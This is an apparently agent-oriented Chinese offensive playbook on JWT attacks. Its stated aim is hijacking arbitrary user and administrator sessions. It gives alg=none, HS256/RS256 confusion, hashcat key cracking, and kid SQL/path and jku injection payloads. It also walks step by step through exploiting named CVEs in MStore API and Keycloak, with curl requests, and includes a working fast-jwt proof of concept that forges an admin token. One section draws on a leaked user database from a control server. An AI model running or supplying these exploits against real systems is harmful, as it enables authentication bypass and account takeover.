---
name: jwt-attacks
aliases: ["kid能不能注SQL", "jku头指向我服务器", "alg改成none还能过吗", "弱密钥字典跑一下"]
description: "JWT 攻击家族: alg混淆/弱密钥/kid-jku注入/IDP令牌签名缺验。触发: jwt, jose, jwt none, 令牌伪造。"
tags: [active_session]
---

# JWT 攻击家族(JWT Attacks)

核心公式:**签名校验点 × 身份来源 × 令牌作用域**。三类打法:①签名没验/验错 → 自己签;②签名验了但密钥可猜/可换 → 密钥攻击;③签名没问题但 claim 语义没查 → 伪造身份字段。目标是任意用户/管理员会话。

## 打法矩阵

| 形态 | 操作 | 判据 |
|---|---|---|
| alg=none / 变体 | header `{"alg":"none"}` 去签名(`none`/`None`/`NONE`/`nOnE`) | 服务端未硬编码期望算法 |
| HS256/RS256 混淆 | 用公钥当 HMAC 密钥签 HS256 | 服务端按 header.alg 选算法且用公钥验签 |
| 弱密钥爆破 | `hashcat -m 16500 jwt.txt wordlist` / jwt_tool | 库/示例默认密钥、短密钥、空密钥 |
| kid 注入 | `kid: ../../dev/null` / `kid: ' OR 1=1--` / kid 指向自己的 JWKS | kid 拼进文件路径/SQL/JWKS URL |
| jku/x5u 头注入 | 指向攻击者 JWKS 端点,放自己公钥 | 服务端信任 header 里的 JWKS 地址 |
| claim 语义伪造 | 改 `sub`/`uid`/`role`/`phone`/`isAdmin`/`type` | 只验签不查权限归属(水平/垂直越权) |
| **IDP 令牌签名缺验** | 第三方登录令牌(Google/Firebase/Apple/微信)只解 payload 不验签 | 见下 CVE-2026-13447 |
| 密钥泄露后续 | `secret_key_base`/JWKS 私钥/`.env` 泄露 → 无限自签 | 任意文件读取类洞的下一跳 |

## 实例: Mstore API(Firebase Phone Auth)未认证 JWT 伪造 — CVE-2026-13447(CVSS 9.8,2026-09)

WooCommerce/WordPress 移动端后端插件 **inspireui MStore API ≤ 4.20.0**:`FirebasePhoneAuthHelper::verify_id_token()` 只解码并检查 `alg`/`kid`/`aud`/`iss`,**从不调 openssl_verify() 校验签名** → 用 Firebase 项目的公开信息即可伪造任意手机号的身份令牌。
```
1) 自建 RSA 密钥对,自签一个 Firebase 风格 ID token(payload: 目标 phone_number / user_id / aud=该项目)
2) 调插件公开的手机登录端点(带该 token)
3) 插件信任 → 以该手机号身份登录/自动创建 WordPress 账号 → 访问确认已有账号(未认证远程,9.8)
```
**通用化(重点)**: 所有"用第三方身份令牌登录"的应用(Firebase/Auth0/Cognito/微信/Apple 登录)都要测这条 —— 抓包/读客户端确认服务端**是否真的回调 IDP 证书端点验签**,还是只 base64 解 payload。MStore 系还常见整片 REST 面(`/wp-json/mstore/v1/*`),拿到账号后接 WooCommerce 收款地址/订单/卡密面。
- 来源: https://app.opencve.io/cve/CVE-2026-13447

## 验证标准
- 有效 = 用伪造令牌访问**需要身份的接口**返回目标用户真实数据(不是 200 空壳/HTTP 500)
- 改 claim 前先取一个合法令牌作基线,一次只改一个字段做差分
- 拿到 `secret_key_base` / JWKS 私钥才算闭环(可无限自签)

## 脚本
scripts/jwt_toolkit.py — 解码 / alg 变形 / HS-RS 混淆 / 弱密钥字典爆破 / kid 注入 payload 生成

## active_session 校验的 null 短路（2026-10 财神 控制端 实锤）

Node/Express 自签 JWT 常见校验：
```js
if (user.active_session && decoded.sessionId !== user.active_session) return 401;
```
- `active_session = null` 的账号（新建/未登录）**跳过比对** → userId 对就给过，sessionId 随便填
- 从泄漏的 SQLite（如 `fisher.db`）读 `users.active_session`：非 null 用真实值签，null 账号随便签
- 判据：同一批账号 401/200 并存 = session 比对问题，不是签名问题

## fast-jwt：非空白前缀复活 RSA→HS256 混淆（CVE-2026-107722，2026-11）

`CVE-2026-34950` 的补丁在 `src/crypto.js` 的 `performDetectPublicKeyAlgorithms()` 里加了 `key.trim()`。但 `String.prototype.trim()` **只剥 ECMAScript 定义的空白字符**，而 PEM 检测正则 `/^-----BEGIN(?: (RSA))? PUBLIC KEY-----/` **锚定位置 0**。任意**非空白前导字节**都让正则失配 → 掉进 HMAC fallback 分支 → RSA 公钥被当 HMAC 共享密钥用。

**利用前提和 CVE-2026-34950 一模一样**：攻击者知道目标公钥（公钥本来就是公开的），且目标加载 key 的来源可能带非空白前缀（DB 列编码损坏、YAML 内联注释、从格式化文档复制粘贴、带 HTTP 头残留）。**不是**攻击者去控制 key，而是目标部署本身就脏。

受影响 `fast-jwt >= 6.2.0, <= 6.2.4`，修复 6.3.0。它是 `@fastify/jwt` 的默认后端，Fastify 系 Node API 一大片。

### PoC（实测 6.2.2，12 行）

```js
'use strict';
const { createHmac, generateKeyPairSync } = require('node:crypto');
const { createVerifier } = require('fast-jwt');

const { publicKey } = generateKeyPairSync('rsa', { modulusLength: 2048 });
const pem = publicKey.export({ type: 'pkcs1', format: 'pem' }).toString();

const key = '# some comment\n' + pem;   // ← 目标侧加载到的 key（前导注释）

const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
const h = b64({ alg: 'HS256', typ: 'JWT' });
const p = b64({ admin: true, sub: 'attacker' });
const sig = createHmac('sha256', key).update(h + '.' + p).digest('base64url');

const verifier = createVerifier({ key });
console.log(verifier(h + '.' + p + '.' + sig));   // { admin: true, sub: 'attacker' }
```

### 前导字节矩阵（作者全量验证）

| 前导内容 | 结果 |
|---|---|
| `# some comment\n` + PEM | 绕过 |
| `U+0000`(NUL) / `U+0001`(SOH) / `U+0008`(BS) / `U+001B`(ESC) / `U+007F`(DEL) + PEM | 绕过 |
| `U+200B`(ZWSP) / `U+200D`(ZWJ) + PEM | 绕过 |
| `HTTP/1.1 200 OK\r\n\r\n` + PEM | 绕过 |
| PGP wrapper 文本 + PEM | 绕过 |
| `.` + PEM | 绕过 |
| `U+FEFF`(BOM) + PEM | **不绕过**（trim 会剥掉 BOM） |

### 调用方配置决定死活

| 配置 | 脆弱? |
|---|---|
| `createVerifier({ key })` 无 allowlist | 脆弱 |
| `createVerifier({ key: asyncCallback })` | 脆弱 |
| `createVerifier({ key, algorithms: ['RS256'] })` | **安全** |
| `createVerifier({ key, algorithms: ['HS256'] })` | 脆弱（攻击者正好用 HS256 匹配） |

打站顺序：先指纹 `fast-jwt 6.2.0–6.2.4`（`package.json` / error stack / `@fastify/jwt` 版本）→ 拿目标公钥（JWKS 或 `/public.pem`）→ 挑一个非空白前导字节自签 HS256 → 打需要身份的接口。如果目标 key 是干净 PEM（无前缀），这条路不通，转 kid/jku 注入。

同批 2026-11 npm 高危实测台账见 `ghsa-skill-builder/references/ghsa-2026-11-npm-critical.md`。

## Keycloak JWT 算法混淆绕过（CVE-2026-11800，2026-11，修 26.6.4）

`keycloak-services` ≤26.6.3 的 **JWT Authorization Grant** flow 有算法混淆：攻击者持**合法 client credentials**，
构造一个 `typ=JWT` 且 `alg` 与签名算法不匹配的 assertion，服务端仍按声明的 alg 验签 → **签名验证被绕**。
拿到 assertion 后可申请任意 **federated user** 的 scoped token（含 admin 角色的用户）。

**前提**：目标启用了 JWT Authorization Grant（非默认，但 federation 场景常见），且攻击者有一个有效的 client_id/secret。

```bash
# 1) 探是否启用
curl -s https://kc/realms/<realm>/.well-known/openid-configuration | grep -o 'grant_types_supported.*'
# 看有没有 urn:ietf:params:oauth:grant-type:jwt-bearer

# 2) 用合法 client 换 token，assertion 用 HS256 配上公钥当 key 的经典混淆
curl -s -X POST https://kc/realms/<realm>/protocol/openid-connect/token \
  -d grant_type=urn:ietf:params:oauth:grant-type:jwt-bearer \
  -d client_id=<合法client> -d client_secret=<合法secret> \
  -d assertion=<伪造JWT>
```

同批还有 5 条 keycloak-services（UMA 权限范围越权、URI 路径授权绕过、禁用客户端重新启用接管、大小写不敏感 XSS、任意信息泄露），
详见 `infra-daemon-vuln-matrix/references/java-ruby-2026-11-osv-critical.md`。

---

## 脚本清单

本卡自带 1 个脚本（`scripts/` 目录），全部可 `-h` / `--help` 查看参数。

| 文件 | 用途 |
|---|---|
| `jwt_toolkit.py` | jwt-attacks: jwt toolkit.py |

```bash
cd /root/.hermes/skills/security/jwt-attacks/scripts
for f in *.py *.sh; do [ -e "$f" ] || continue; echo "=== $f"; head -3 "$f" | sed -n "/^#/p" | head -2; done
```
